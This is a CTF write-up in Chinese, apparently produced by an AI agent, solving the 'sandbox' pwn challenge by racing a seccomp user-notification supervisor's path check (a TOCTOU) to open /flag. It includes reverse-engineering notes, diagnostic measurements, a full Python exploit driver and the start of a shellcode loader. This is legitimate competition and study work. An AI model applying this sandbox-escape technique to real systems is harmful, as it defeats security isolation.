# [SUSCTF@2026 279] sandbox — Writeup

## 题目与已知条件

- **题号 / 名称 / 分类 / 难度 / 分值**：279 sandbox / Pwn·Medium / **600**（题面文件头部逐字写 `580分`，平台台账与元数据记 600，两个数字并列保留、不取平均）
- **赛事**：SUSCTF@2026 正赛（平台 `ctf.seusus.com`，`game_id=9`；队伍 Lucifer / team 239）
- **出题人**：lanpesk（逐字取自题面末行 `> 出题人：lanpesk`）
- **授权目标 / 附件**：`exp\seusus-ctf\chal\9\279-sandbox\pwn` — ELF 64-bit x86-64，**14464 B**，MD5 `11f6e86799571d087ceee0ae5fe45ab8`，SHA-256 `55738a550a581df433c3cf707fcce1e40cb1a4f4beb30009dff900612dcd0034`；保护 **Full RELRO / Canary / NX / PIE / FORTIFY / SHSTK / IBT**
- **容器**：raw TCP **9999**（只能经平台 traffic 隧道 `wss://ctf.seusus.com/api/traffic/<token>?port=9999` 到达；平台元信息描述 `seccomp sandbox, try escape.`）
- **题面原文**（逐字抄，关键句加粗）：

  > # [279] sandbox  (Pwn/Medium) 580分
  >
  > **Try escape**
  >
  > env - ubuntu:latest
  >
  > \> 出题人：lanpesk

- **Flag 格式要求**：小写前缀 `susctf{...}`（**不是** `SUSCTF{`）；无大小写敏感性说明，按平台默认逐字提交
- **远程命中次数**：拿到 traffic token 后**第 1 次连接即命中**（远程路径 `/flag`）

## 关键事实（初始盘点）

每条都是「命令/请求 → 回显 → 由此确定的事实」：

- `D:\AI\dsh\ctf-venv\Scripts\python.exe -c "from pwn import *;print(ELF('pwn').checksec())"` → `Full RELRO / Canary / NX / PIE / FORTIFY / SHSTK / IBT` ⇒ 没有可写 GOT、有 canary、有 PIE，**入口不在内存破坏**，只能在程序自己的沙箱逻辑上打。
- `objdump -d -M intel pwn > disasm.txt` → **738 行**（37700 B）；`main@0x1380` 先 `setvbuf(stdout/stderr/stdin, _IONBF)`，再 `socketpair(AF_UNIX, SOCK_STREAM, 0, sv)` + `fork` ⇒ 双子进程结构：子进程进沙箱，父进程留守。
- 同上反汇编：子进程 `prctl(PR_SET_NO_NEW_PRIVS,1)` → `syscall(317 /*seccomp*/, 1 /*SET_MODE_FILTER*/, 8 /*NEW_LISTENER*/, filter)`，并把返回的 **listener fd** 用 `SCM_RIGHTS`（`cmsg_len==0x14`，`fd=cmsg[0x10]`）交给父进程 ⇒ 父进程是**用户态监督者**，不是普通父壳。
- 15 条 BPF 逐条还原（`notes.md` §2 表格）：`arch==0xc000003e`；`nr<0x40000000`（杀 x32）；`nr<=64` 才放行，其中 `open(2)` → `RET 0x7fc00000`（`SECCOMP_RET_USER_NOTIF`）、`execve(59)`/`kill(62)` → `RET 0x80000000`（`KILL_PROCESS`）；`nr>64` → `KILL` ⇒ `openat(257)`、`getdents64(217)`（列目录）、`mkdir/rmdir/link/symlink/rename(82-88)`、`readlink(89)`、`chdir/fchdir(80/81)`、`ptrace(101)`、`process_vm_*`、`userfaultfd(323)` **全部被 KILL**；`fork(57)`/`clone(56)`/`mmap`/`socketpair`/`shm*` 可用。
- 子进程尾部：`puts("Try escape")` → `printf("shellcode: ")` → `mmap(NULL,0x1000,RWX,PRIVATE|ANON)` → **只 `read(0, sc, 0x1000)` 一次** → `call sc` ⇒ 载荷 >0x1000 必被截断，且没有第二次读。
- `objdump -s -j .rodata pwn`（控制台副本落盘 `rodata.txt`，986 B）→ 可见 `/proc/%d/mem`、`flag`＋`proc`＋`dev`、`Try escape`、`shellcode: `、`recv listener`、`etup fork` ⇒ 黑名单常量与提示语就在题面二进制里。
- 监督者检查函数 `0x19c0`：`process_vm_readv(notif.pid, {buf,0x1000},1, {notif.data.args[0],0x1000},1, 0)`（失败回退 `snprintf("/proc/%d/mem")` → `open` → `pread`）→ `buf[0xfff]=0` → 必须 `memchr(buf,0,n)` 找得到 NUL → `strcasestr` 查 `flag`/`proc`/`dev`（大小写不敏感，命中即拒）⇒ 检查发生在**内核执行 `open` 之前**，且每次都从用户内存重读 0x1000。
- 语义实测（隔离环境 `/root/zz279/`，详见 `notes.md` §7）：`open("干净且存在")` → **3**（真 fd，能读回文件内容）；`open("含 flag 的路径")` → **-1**（`resp.error=-1`）；`open("干净但不存在")` → **-2 / ENOENT** ⇒ 第三条是铁证：`CONTINUE` 真的让内核执行了系统调用，而不是被监督者吞掉。
- `diag1.s`：200 次 `open` 全跑完 ≈ **11 ms**（含进程启动）⇒ 单次通知往返 ≈ **50 µs**，竞态窗口在微秒量级 ⇒ 必须循环刷，不能单发赌。
- `python exp279.py wsl` → `Try escape` / `shellcode: /flag` / `TESTFLAG{local_wsl_279}`（1.37 s，`local_run1.txt`）⇒ 两段式投递 + 共享页翻转在本地闭环成立（该次输出后来因共用目录被判**归属不可靠**，见「失败与调整」）。
- 平台 API `node exp\mcp-browser\seusus-http.mjs /api/game/9/challenge/279/instance` → **HTTP 403 permission denied** ⇒ 自取 instance 元信息的路走不通，traffic token 必须由主控给。

## 关键假设（可证伪）

| # | 假设 | 验证方式 | 结论 |
|---|---|---|---|
| 1 | `SECCOMP_USER_NOTIF_FLAG_CONTINUE` 是「内核重新执行原 syscall」，参数指向的用户内存会被**第二次**读取 ⇒ 检查与使用之间存在 TOCTOU | ① 三发语义实测（干净且存在→3、含 `flag`→-1、干净但不存在→**-2 ENOENT**）；② 共享页 + 翻转线程抢窗口 | ✅ **证实**：`-2` 证明内核确实执行了 `open`（否则不会 ENOENT）；随后竞态命中真文件三次（`out_remote_01.bin`） |
| 2 | 翻转线程背靠背两个 store 就够，中间值对外部读者天然可见（不需要 pacing） | `diag4.s`（两 store 背靠背，30 次采样）；`diag6.s` 扫延迟（每个延迟 200 次采样） | ❌ **证伪**：`DELAY=1` → clean **0**/200（只见后写值）；`DELAY≥200` → 94/106、90/110 约各半 ⇒ 必须插延迟并随机化 |
| 3 | 路径候选命中目录也「无害」（不 `close` 不影响后续候选） | `diag7.s` 单页 100000 次尝试，统计返回值分布 | ❌ **证伪**：前 74402 次真赢 10240 次（13.8%）后，剩下 25598 次**全是 `EMFILE(-24)`** 且不再产生通知 ⇒ 必须 `S_ISREG` + 失败即 `close` |
| 4 | 载荷可以一次投递（8794 B 主体一次性写进去） | 反汇编里 `read(0,sc,0x1000)` 的调用点数 + 单次投递试探 | ✅ **证实**：全二进制只有**一处** `read(0,sc,0x1000)`；单次投递被截断，改成「stage0(98 B) → 等 `shellcode: ` → u64 长度 + 8794 B 主体」后命中（判据见 `notes.md` §5.3 与死路库同名条目） |
| 5 | 路径层花招（symlink/硬链接指向 flag、换目录、列目录找文件名、`userfaultfd` 卡住监督者）可以绕过检查 | 逐条还原 15 条 BPF 的 nr 判据，核对每个花招所需 syscall 号 | ❌ **证伪**：上述 syscall 号全 >64（`nr>64 → KILL`），或本身就是 `openat`/`execve` ⇒ 唯一入口只有 `open(2)` 本体 |
| 6 | 同机共用目录里「读到了 flag」就能证明是**我的**载荷跑出来的 | 隔离目录 `/root/zz279/` + 载荷首行独有标记 `Z9`（`marker: .ascii "Z9\n"`），只采信带标记的输出 | ✅ **证实**：污染真实发生过（`/root/sb`、`D:\AI\dsh\sb279` 里的 `exploit.bin` 被另一 agent 换成 14435 B 的 recon 载荷，md5 `af4a200e…`）；加标记后输出归属可判，远程原始输出首行正是 `Z9` |

## 实际步骤与命令

### 1. 静态还原：checksec + 全量反汇编 + rodata

```bash
D:\AI\dsh\ctf-venv\Scripts\python.exe -c "from pwn import *;print(ELF('pwn').checksec())"
objdump -d -M intel pwn > disasm.txt
objdump -s -j .rodata pwn        # 控制台副本落盘 rodata.txt
```

观察：checksec 打出 `Full RELRO / Canary / NX / PIE / FORTIFY / SHSTK / IBT`；`disasm.txt` 37700 B、**738 行**，`main@0x1380` 里 `setvbuf`＋`socketpair`＋`fork` 三连，子进程侧有 `prctl`/`process_vm_readv`/`strcasestr` 各 2–4 处符号 ⇒ 结构是「子进程沙箱 + 父进程用户态监督者」。`rodata.txt` 里能直接读到 `/proc/%d/mem`、`flag`+`proc`+`dev`、`Try escape`、`shellcode: ` ⇒ 黑名单与提示语都在题目二进制内，不必猜。

### 2. 反向语义：确认 `CONTINUE` 真的执行了 syscall

```bash
# 隔离工作目录 + 自有文件名（避免与同机另一个 agent 的同名文件互踩）
wsl -e bash -c 'mkdir -p /root/zz279 && cp /mnt/d/AI/dsh/zz279/pwn /root/zz279/pwn279 && chmod +x /root/zz279/pwn279'
```

观察：实测程序 `t2.s` / `diag1.s` / `diag3.s` / `diag4.s` / `diag6.s` / `diag7.s`，汇编源码未保留，回显存于 `notes.md` §5/§6/§7 与 `evidence-index.md`「反向出的语义」一节。

| 探测 | 回显 | 判断 |
|---|---|---|
| `open("/root/sb/aaa")`（干净且存在） | **3**（真 fd，读回文件内容） | 干净串被 `CONTINUE` → 真开 |
| `open("/root/sb/flag/flag")`（含 `flag`） | **-1** | 命中黑名单 → `resp.error=-1` |
| `open("/root/sb/zzz")`（干净但不存在） | **-2 / ENOENT** | 内核**确实执行**了 `open` ⇒ `CONTINUE` 不是「放行但不调用」 |
| `diag1.s`：200 次 `open` | ≈ 11 ms 跑完 | 单次通知往返 ≈ 50 µs，窗口极窄 |
| `diag3.s`：`fork`＋`MAP_SHARED\|MAP_ANONYMOUS` | 共享计数器 0 → 0x179dd3e9 → … | 沙箱内 `fork` 与共享匿名页都可用（TOCTOU 的物质基础） |
| `diag4.s` / `diag6.s`：两 store 背靠背 vs 加延迟 | clean 采样 0/200 vs 约各半 | 见「失败与调整」第 1 条 |

### 3. 隔离构建 + 带标记的 stage-1 载荷

```bash
wsl -e bash /mnt/d/AI/dsh/zz279/z_build.sh          # 隔离构建（as + objcopy + 拼 payload）
python gen_sc.py                                    # 生成 20 候选的 stage-1 汇编
```

观察：`z_build.sh` 打印 `8794 exploit.bin / 98 stage0.bin / 8900 payload.bin`，并 `md5sum` 比对 `/root/zz279/pwn279` 与题目 `pwn` **同哈希 `11f6e86799571d087ceee0ae5fe45ab8`**（我用的是同一个二进制，没有换包装）。`gen_sc.py` 打出 `wrote …\exploit.s` × 2（工作区 + WSL 镜像）、`candidates: [20 条]`；生成的 `exploit.s`（31046 B）里可见 `marker: .ascii "Z9\n"`、`sep: .ascii "\n---\n"`、`nofind: .ascii "EXPLOIT-DONE-279\n"`，每个候选前都插了 `mov eax,4 /*stat*/` + `and eax,0xf000 / cmp 0x8000`（`S_ISREG` 预筛），翻转线程尾部 `delay:` 用 LCG（`imul r8,r8,1103515245; add r8,12345; and ecx,0x7ff; add ecx,200`）⇒ 20 个候选共用一页共享内存、按 qword 翻转，且每次尝试带 200–2247 cycles 随机延迟。

### 4. 本地两段式闭环（含目录 fd 泄漏回归）

```bash
wsl -e python3 /mnt/d/AI/dsh/zz279/z_drv.py 50
wsl -e bash /mnt/d/AI/dsh/zz279/z_verify.sh        # 阶段 A：/flag + CWD 下同名目录 flag；阶段 B：只留 /home/ctf/flag.txt
```

观察：`z_drv.py`（961 B，两段式：收 `shellcode: ` → 发 `stage0.bin` → 等 0.4 s → 发 `u64 len + exploit.bin`）稳定打印 `shellcode: Z9` / `/flag` / `ZTESTFLAG{iso279_a1b2c3}`；`z_verify.sh` 阶段 B 打印 `/home/ctf/flag.txt` / `LONGPATHFLAG{long_path_ok}`（第二个 qword 命中，验证任意路径长度）；`robust_local.txt` 记录连跑 5 次、每次 1.4–1.5 s 全部命中（该文件用的 `/flag` 值是早期 `TESTFLAG{local_wsl_279}`，**归属不可靠**，仅作可重复性参考）。

### 5. 远程：起隧道 + 两段式投递

```powershell
# 平台隧道：<traffic> 是题目实例 token；先清代理变量（本机必须，否则 Node 连不上 WS）
Remove-Item Env:HTTPS_PROXY,Env:HTTP_PROXY,Env:https_proxy,Env:http_proxy,Env:NODE_USE_ENV_PROXY,Env:NO_PROXY,Env:no_proxy -ErrorAction SilentlyContinue
node wsrx279.mjs <traffic> 9999 29999
```

```bash
python exp279.py 127.0.0.1 29999 200        # 第 1 次尝试即命中
```

观察：`remote_run1.log`（UTF-16LE 控制台副本，1316 B）逐字为 `[*] attempt 1/200 -> 127.0.0.1:29999` → `[+] Opening connection to 127.0.0.1 on port 29999: Done` → `--- attempt 1 raw ---` → 载荷原始输出（首行 `Z9`、随后 `/flag`、`flag`、`./flag` 三条路径各打出一份文件内容）→ `EXPLOIT-DONE-279` → 驱动收尾 `FLAG: susctf{SECcoMp_UsErN0t1fY-TOctoU23ee203f5}`，并把原始字节落盘 `out_remote_01.bin`（182 B）。三个候选路径命中**同一段内容** ⇒ 远程 CWD = `/`，`flag`/`./flag` 是同一 inode 的相对写法。

## 证据与产物路径

全部在本会话用 `Get-Item`＋`Get-FileHash`（等价 `Test-Path` 逐个核过）验证存在，大小为字节；路径相对 `D:\AI\deepseek harness\dsh666\`：

- `exp\seusus-ctf\279-sandbox\out_remote_01.bin` — **flag 第一现场原始输出**（182 B，sha256 `b66ca553d16483430efafaf1eeb38d2a00f459c83cf8205722042eb675c58022`；flag 串逐字出现 **3** 次，首字节 `5a 39 0a` = `Z9\n`，尾 16 字节 `58504c4f49542d444f4e452d3237390a` = `XPLOIT-DONE-279\n`）
- `exp\seusus-ctf\279-sandbox\remote_run1.log` — 远程那次完整控制台（UTF-16LE，1316 B，`37632cd7423a5b474b26463acd4a2c6f3de2087fd3ac86fb7273908d06024796`；首 2 字节 `ff fe` = BOM，串里含 `29999`）
- `exp\seusus-ctf\279-sandbox\FLAG.txt` — 驱动落盘的 flag 串（42 B，`ffed8834af407366788381fdf0dad31b069e4198468b2a184c30f4573a6deb86`）
- `exp\seusus-ctf\279-sandbox\out_remote_02.bin` — **本地 `z_bridge.py` 演练**留下的 environ dump（556 B，`e6ec8a1e0fdeb0c035afa5062e0085f0523b6ad174c4bf1b0281768a8d1bec0c`；内容首行 `Z9`、第二行 `/proc/self/environ`、可见 `PWD=/root/zz279` ⇒ 证明它是本地桥那次，不是远程）
- `exp\seusus-ctf\279-sandbox\notes.md` — 逆向笔记：filter 逐条语义、监督者逻辑、漏洞、2 个坑、胜率实测（6852 B，`a93dcfec63fe50a5312cfeabf58e19ee4b6e822616503c7be3eb5adc8f4fd32e`）
- `exp\seusus-ctf\279-sandbox\gen_sc.py` — stage-1 汇编生成器：20 候选 + `stat` 预筛(`S_ISREG`) + 竞态 open + 命中即 dump 继续 + `Z9` 标记（9745 B，`b29e30162d5ef55b760c5fc7e82092c482685ba67e0b69315fd34a44ea5b1522`）
- `exp\seusus-ctf\279-sandbox\exp279.py` — 驱动：`wsl` 本地 / `<host> <port> [tries]` 远程（两段式投递 + flag 正则 + 重试循环）（4866 B，`ee52ff400d97d1557e94c67bc5534b8c781a8cb699f10f2767e48c607938b2dc`）
- `exp\seusus-ctf\279-sandbox\exploit.s` — 生成的 stage-1 汇编（20 候选版，31046 B，`02864ac62b216b1b86cbc2b86d3eb8ef310adf457d1e6836c3003e46df66b22b`）
- `exp\seusus-ctf\279-sandbox\disasm.txt` — `objdump -d -M intel` 全量反汇编（37700 B / **738 行**，`36ce4a0c1916eaf7b5ed97240b20f4322f01bb3090dc573c6f768e3ada244392`）
- `exp\seusus-ctf\279-sandbox\rodata.txt` — `objdump -s -j .rodata` 控制台副本（986 B，`5581b30dda2d9e2a33490a69178abe43a50c386649b0b787fd8b401db85ee251`）
- `exp\seusus-ctf\279-sandbox\wsrx279.mjs` — 自研 WSRX 隧道（2086 B，`d55498e4b2f8934a43c8e0265f37a4b84f34a2ddf2b2b76c26f4c28de66342e3`；与 `D:\AI\dsh\zz279\wsrx279.mjs` 同哈希）
- `exp\seusus-ctf\279-sandbox\local_run1.txt` — 早期本地 `exp279.py wsl` 输出（272 B，`13bfa7c531317f380179da9b9ecdb5fd36ce078dc75e1a83af887b73f83d4ea8`；`TESTFLAG{local_wsl_279}`，归属不可靠）
- `exp\seusus-ctf\279-sandbox\robust_local.txt` — `robust.sh` 连跑 5 次记录（1520 B，`aa0fcacf25d69fc81ec2c1ccc3b946d008b2d2aca2127a0c0d81613eaf9b1737`）
- `exp\seusus-ctf\279-sandbox\tunnel.log` — 占位 token 的隧道失败回显（214 B，`b889bae8949de86e6ab7725c3bcd056e6ae832cd455a1c98db58c8b3887ccdc8`；`[bridge] … DUMMYTOKEN123456789` + `[ws] 关闭 code=1006 共收 0 字节`）
- `exp\seusus-ctf\279-sandbox\kb_append.py` — 把两条沉淀写进 `手法库.md` / `死路库.md` 的脚本（4896 B，`934244062e522cefd636608e88a0bc50953503bd203510b6e44593e389b12e6a`）
- `exp\seusus-ctf\chal\9\279-sandbox\pwn` — 题目二进制（14464 B，md5 `11f6e86799571d087ceee0ae5fe45ab8`）
- `exp\seusus-ctf\chal\9\279-sandbox\题面.md` — 题面原文（94 B，`83a4d619a524bb412ca293a45a4780c6ddec2e69a5699b22aa67391a1943a165`）
- 台账：`exp\seusus-ctf\279-sandbox\flag-ledger.md`（2007 B，`63d7c1ddbfe8ccf2b383b5a0870f878c2619cae300c598f3fcb1080ac3292f04`）、`challenge-board.md`（3899 B，`5e8c80ddba5914b9911e2439ea968df5c139830eae5949a5fcc1d5090a774bb7`）、`evidence-index.md`（8588 B，`5eeec6793c16217fdc2f0c4f689c0679b742528601f7233c42a026560271baef`）
- **工作区外但已 `Test-Path` 核过**（`D:\AI\dsh\zz279\`，隔离构建目录）：`stage0.s`（861 B，`212eb2f67ac62386128c6f30cce1a66c5f1406793d6992acd8cb4dd7b638314d`）、`stage0.bin`（98 B，md5 `feb72f7872f4310e0b5d7a7c919a2215`）、`exploit.bin`（8794 B，md5 `f3437581d6d937896943ea42facc393b`）、`payload.bin`（8900 B，md5 `f739705d1616b94d9be210f18ab48f1e`）、`cands.txt`（249 B）、`z_build.sh`（754 B）、`z_drv.py`（961 B）、`z_bridge.py`（1519 B）、`z_run_remote.ps1`（1870 B）、`z_verify.sh`（726 B，sha256 `f74dacf33c2198d5f9d569301d2811b3a0dc0b1d7ca7d5ac59a0d18de6bc21c9`）、`pwn`（14464 B，与 chal 同哈希）、`exploit.s`（31046 B，与工作区同哈希）
- **源记录未保留**（不列为证据）：`t2.s` / `diag1.s` / `diag3.s` / `diag4.s` / `diag6.s` / `diag7.s` / `robust.sh` 的汇编与脚本本体（结论保留在 `notes.md` §5–§7）；`z_verify.sh` 的 `zA.out` / `zB.out`（留在 WSL 侧 `/root/zz279/`，未镜像回工作区）。另：源 WP 落盘清单里的 `exp/seusus-ctf/279-sandbox/stage0.s` **在工作区实际不存在**，权威副本即上一条外部路径

## 有效路线

checksec 排除内存破坏 → 反汇编认出 seccomp(NEW_LISTENER)＋ioctl(NOTIF_RECV/SEND) 的用户态监督者 → 语义实测证明 CONTINUE 真执行 syscall（干净不存在 → -2 ENOENT）⇒ 路径串检查与内核取串之间有 TOCTOU → fork + MAP_SHARED 共享页起带 LCG 随机延迟的字节翻转线程（背靠背 store 会被 store buffer 合并，必须 pacing）→ 主进程死循环 open()，候选路径用不受监督的 stat() 预筛 + S_ISREG 防 fd 泄漏打满 → 监督者采到干净串 CONTINUE、内核再读采到真路径 ⇒ 真 fd → read + write 出 `/flag`

## 失败与调整

- **翻转线程不加延迟**：同一地址背靠背两个 store 被 store buffer 合并，中间值对外部读者**永不可见**（`diag4.s` 30/30 采样只见后写值；`diag6.s` `DELAY=1` → clean **0**/200）—— 现象是「怎么刷都赢不了」，当时还误判成「偏移 0 能赢、偏移 8 不能」 ⇒ 调整：两次 store 之间插 `mov rcx,N; dec/jnz` 延迟，并把 N 用 LCG 随机化（`D = 200 + (rand & 0x7ff)`），既保证中间值可见（`DELAY≥200` → 约各半），又把「监督者读」与「内核读」的相位打散。
- **想靠路径层花招绕过检查**：symlink/硬链接指向 flag、`chdir` 到 flag 目录、`getdents64` 列目录找文件名、`userfaultfd` 卡住监督者 —— 这些 syscall 号全 >64（`openat(257)`/`getdents64(217)`/`mkdir…rename(82-88)`/`readlink(89)`/`chdir(80)`/`ptrace(101)`/`userfaultfd(323)`）被 filter 直接 `KILL_PROCESS` ⇒ 调整：放弃旁路，正面打 `open(2)` 本体 —— 被审查的只有这一个 syscall，反过来把 `stat()` 当成**免费预筛**（存在性 + `S_ISREG`），再逐个抢竞态。
- **命中目录候选不 `close`，fd 表被打满**：`open` 目录成功但 `read` 返回 `EISDIR`，每赢一次泄漏一个 fd；10240 个用满后**所有** `open` 直接 `EMFILE(-24)` 且**不再产生通知** —— 现象是「前面几个候选跑得飞快、后面的候选永远打不开」（`diag7.s` 末尾 25598 次全 `-24`） ⇒ 调整：`stat`/`fstat` 判 `(st_mode & 0xf000) == 0x8000`，不合格立即 `close` 后重试；`z_verify.sh` 里专门放一个同名目录 `flag/` 当回归用例。
- **一次投递整个载荷**：子进程只 `read(0, sc, 0x1000)` **一次**，8794 B 主体一次性写入会被截断，且第二个 `read` 永远等不到数据（父进程已经把字节全消费） ⇒ 调整：两段式 —— 先发 98 B 的 `stage0`（`mmap` 新 RWX 区 → 读 u64 长度 → 循环读满 → `jmp`），等 `shellcode: ` 提示出来后再发「长度 + 主体」。
- **共用目录 + 自造测试值导致的「假成功」**：本机 WSL `/root/sb/` 与 `D:\AI\dsh\sb279\` 被**另一个 agent 的同名文件**覆盖（`exploit.bin` 被换成 14435 B 的 recon 载荷，md5 `af4a200e…`），而 `/flag`、`/home/ctf/flag.txt` 里放的是我自造的测试值（`ZTESTFLAG{…}`/`LONGPATHFLAG{…}`）—— 任何 agent 的载荷都能读到，于是「读到测试串」一度被误当成我的成功 ⇒ 调整：换隔离目录 `/root/zz279/` + 自有进程名 `pwn279`，载荷首行固定打印独有标记 **`Z9`**，只采信带 `Z9` 的输出（`local_run1.txt` 里的 `TESTFLAG{local_wsl_279}` 因此被判**归属不可靠**、不计入结论）。
- **隧道连不上/握不上手**：占位 token 起隧道时 `[ws] 关闭 code=1006 共收 0 字节`（`tunnel.log`）；另外带 `Origin` 时网关会在握手后立刻掐断（`code=1005`，0 字节），且 TCP 数据常早于 WS 握手完成到达 ⇒ 调整：用真 traffic token，自研 `wsrx279.mjs` —— 不发 `Origin`/`User-Agent`，并先把早期字节排进队列、`open` 后再冲刷。
- **平台 API 取 instance 元信息被拒**：`/api/game/9/challenge/279/instance` → `HTTP 403 permission denied`（token 无该端点权限） ⇒ 调整：不再自己取元信息，改由主控下发 traffic token，然后一把跑 `z_run_remote.ps1 <token> 29999 200`。

## 结果及验证方法

- **结果**：`susctf{SECcoMp_UsErN0t1fY-TOctoU23ee203f5}`（**42** 字符）
- **验证 ①（真机回显）**：`out_remote_01.bin`（182 B）里 flag 串**逐字出现 3 次**，三条路径 `/flag`、`flag`、`./flag` 命中同一内容；`remote_run1.log`（UTF-16LE 控制台）记录同一次交互以 `FLAG: susctf{...}` 收尾。**归属判别**：① 输出首行是载荷独有标记 `Z9`；② 该日志里的端口是 **29999**（`z_run_remote.ps1` 的 `$LocalPort`，走真隧道），而本地演练用的是 `z_bridge.py` 默认端口 **19998** —— 端口本身就是「哪一次运行」的判别位；`evidence-index.md` 文件表里那条「`out_remote_01/02.bin` 不是远程」的备注指的是演练期产物，其中 `out_remote_02.bin`（556 B、含 `PWD=/root/zz279` 的 environ dump）确实是那次的残留，而 `out_remote_01.bin` 之后被真远程 attempt 1 覆盖（因此内容是真 flag、且不含 environ）—— 这点按**证据内容**判定，不按文件名判定。
- **验证 ②（对照实验／独立机制）**：同一沙箱内三发语义对照 —— `open` 干净且存在 → **3**（真开）；含 `flag` → **-1**（`resp.error=-1`）；干净但不存在 → **-2 / ENOENT**（内核真执行）。第三条证明「拿到 fd」只能来自 `CONTINUE` 之后内核自己取到真路径，而不是监督者放水。
- **验证 ③（字节级核验，长度 + hexdump）**：`FLAG.txt` = **42 B**，与 flag 串长度**逐字节相等**（`==` 断言 True），hex `7375736374667b534543636f4d705f557345724e30743166592d544f63746f553233656532303366357d`（首 7 字节 `7375736374667b` = `susctf{`，末字节 `7d` = `}`）；`out_remote_01.bin` = **182 B**，首 16 字节 hex `5a390a2f666c61670a7375736374667b53` = `Z9\n/flag\nsusctf{S`（标记行 + 路径行 + flag 前缀连在一起，证明这是**执行输出**而不是拼接的字符串）；`remote_run1.log` 首 2 字节 `ff fe` = UTF-16LE BOM、1316 B。
- **验证 ④（本地闭环 + 可重复性）**：隔离环境同一份载荷 3 次独立复跑（`z_verify.sh` 阶段 A/B + `robust_local.txt` 连跑记录）全部命中；`z_verify.sh` 阶段 B 只有 `/home/ctf/flag.txt` 时照样出串，证明不是「写死了 `/flag`」。
- **验证 ⑤（跨路径一致性）**：`/flag`、`flag`、`./flag` 三条路径输出完全相同的 42 字节内容（同一 inode 的绝对/相对写法）⇒ 远程 CWD = `/`，排除了「恰好读到某个无关同名文件」的巧合。
- 按题面以小写前缀 `susctf{` 提交；容器在后续补抓 `/proc/self/environ` 的第 2 次连接时只收到 22 B 后 `code=1006`（实例被回收），不影响结论。

## exp

主脚本 `exp\seusus-ctf\279-sandbox\exp279.py`（`wsl` 本地 / `<host> <port> [tries]` 远程；两段式投递 + flag 正则 + 重试循环），逐字如下：

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 保存路径: exp/seusus-ctf/279-sandbox/exp279.py
"""
SUSCTF 2026 - 279 sandbox (Pwn, 600)  exploit driver.

  ./pwn               <- shellcode
  The binary forks: the child installs a seccomp filter (every syscall <= 64
  allowed except execve/kill; open(2) -> SECCOMP_RET_USER_NOTIF) and jumps into
  our shellcode; the parent acts as the notification supervisor: it reads the
  open() path with process_vm_readv(), rejects (resp.error=-1) when the string
  contains flag/proc/dev, otherwise replies SECCOMP_USER_NOTIF_FLAG_CONTINUE.

  Exploit: TOCTOU on the path string.  A MAP_SHARED anonymous page holds the
  path; a forked flipper toggles one byte inside the banned substring (paced!,
  otherwise the store buffer merges the two stores and the intermediate value is
  never globally visible); the main process spams open().
  When the supervisor samples the clean variant and the kernel then re-reads the
  real path, we get a genuine fd.  ~14% per attempt, measured in isolation.

Usage:
  exp279.py wsl                       local run through WSL (/root/zz279/pwn279)
  exp279.py <host> <port> [tries]     remote (tunnel); retries fresh containers
Payload = stage0.bin + u64 len + exploit.bin  (built by D:\AI\dsh\zz279\z_build.sh)
"""
import os
import re
import struct
import sys
import time

from pwn import context, log, remote, process, sleep

HERE = os.path.dirname(os.path.abspath(__file__))
ALT = r"D:\AI\dsh\zz279"

STAGE0_NAMES = ["stage0.bin"]
EXPLOIT_NAMES = ["exploit.bin"]

ANY_RE = re.compile(rb"[A-Za-z0-9_]{2,20}\{[^}\r\n]{3,120}\}")
# only a flag-ish hit may stop the run early (environ dumps can contain junk braces)
FLAG_RE = re.compile(rb"(?i)[a-z0-9_]*(susctf|ctf|flag|sctf)[a-z0-9_]*\{[^}\r\n]{3,120}\}")


def load(name, names):
    for d in (HERE, ALT):
        p = os.path.join(d, name)
        if os.path.exists(p):
            return open(p, "rb").read()
    for d in (HERE, ALT):
        for n in names:
            p = os.path.join(d, n)
            if os.path.exists(p):
                return open(p, "rb").read()
    raise SystemExit("missing %s (build it in WSL first)" % name)


def one_shot(io, tag, budget=90):
    io.recvuntil(b"shellcode: ", timeout=40)
    io.send(load("stage0.bin", STAGE0_NAMES))
    time.sleep(0.4)
    ex = load("exploit.bin", EXPLOIT_NAMES)
    io.send(struct.pack("<Q", len(ex)) + ex)
    out = b""
    found = None
    end = time.time() + budget
    while time.time() < end:
        try:
            d = io.recv(timeout=5)
        except EOFError:
            break
        if not d:
            break
        out += d
        m = FLAG_RE.search(out)
        if m:
            found = m.group(0)
            break
        if b"EXPLOIT-DONE" in out or b"EXPLOIT-FAILED" in out:
            break
    if found is None:
        m = ANY_RE.search(out)          # note it, but do not treat as the flag
        if m:
            log.warning("brace-string seen but not flag-shaped: %r" % m.group(0))
    with open(os.path.join(HERE, "out_%s.bin" % tag), "wb") as f:
        f.write(out)
    return out, found


def main():
    context.log_level = "info"
    if len(sys.argv) >= 2 and sys.argv[1] == "wsl":
        io = process(["wsl", "-e", "bash", "-c", "cd /root/zz279 && exec ./pwn279"])
        out, found = one_shot(io, "wsl")
        print("=== raw output (wsl) ===")
        sys.stdout.write(out.decode("latin1", "replace"))
        print("\n=== flag:", found, "===")
        return

    if len(sys.argv) < 3:
        raise SystemExit(__doc__)
    host, port = sys.argv[1], int(sys.argv[2])
    tries = int(sys.argv[3]) if len(sys.argv) > 3 else 20

    for i in range(1, tries + 1):
        log.info("attempt %d/%d -> %s:%d" % (i, tries, host, port))
        try:
            io = remote(host, port)
        except Exception as e:                                  # noqa: BLE001
            log.warning("connect failed: %s" % e)
            time.sleep(1)
            continue
        try:
            out, found = one_shot(io, "remote_%02d" % i)
        except Exception as e:                                  # noqa: BLE001
            log.warning("attempt %d error: %s" % (i, e))
            out, found = b"", None
        finally:
            try:
                io.close()
            except Exception:                                   # noqa: BLE001
                pass
        sys.stdout.write("--- attempt %d raw ---\n" % i)
        sys.stdout.write(out.decode("latin1", "replace"))
        sys.stdout.write("\n")
        if found:
            print("=" * 60)
            print("FLAG: %s" % found.decode("latin1", "replace"))
            print("=" * 60)
            with open(os.path.join(HERE, "FLAG.txt"), "wb") as f:
                f.write(found)
            return
        time.sleep(0.5)
    print("no flag after %d attempts" % tries)


if __name__ == "__main__":
    main()
```

前置 stage-1 装载器 `stage0.s`（98 B 二进制；`mmap` 新 RWX 区 → 读 u64 长度 → 循环读满 → `jmp`，用来绕开父进程「只 `read` 一次 0x1000」的限制）：

```asm
# 保存路径: D:\AI\dsh\zz279\stage0.s   (= 源 WP 记的 exp/seusus-ctf/279-sandbox/stage0.s，工作区已无)
.intel_syntax noprefix
.global _start
# stage0: mmap a fresh RWX region, read a u64 length + that many bytes of the real
# exploit (looping until complete), then jump to it.  Robust against TCP
# segmentation and against the parent's own single read() of up to 0x1000 bytes.
_start:
  mov eax, 9
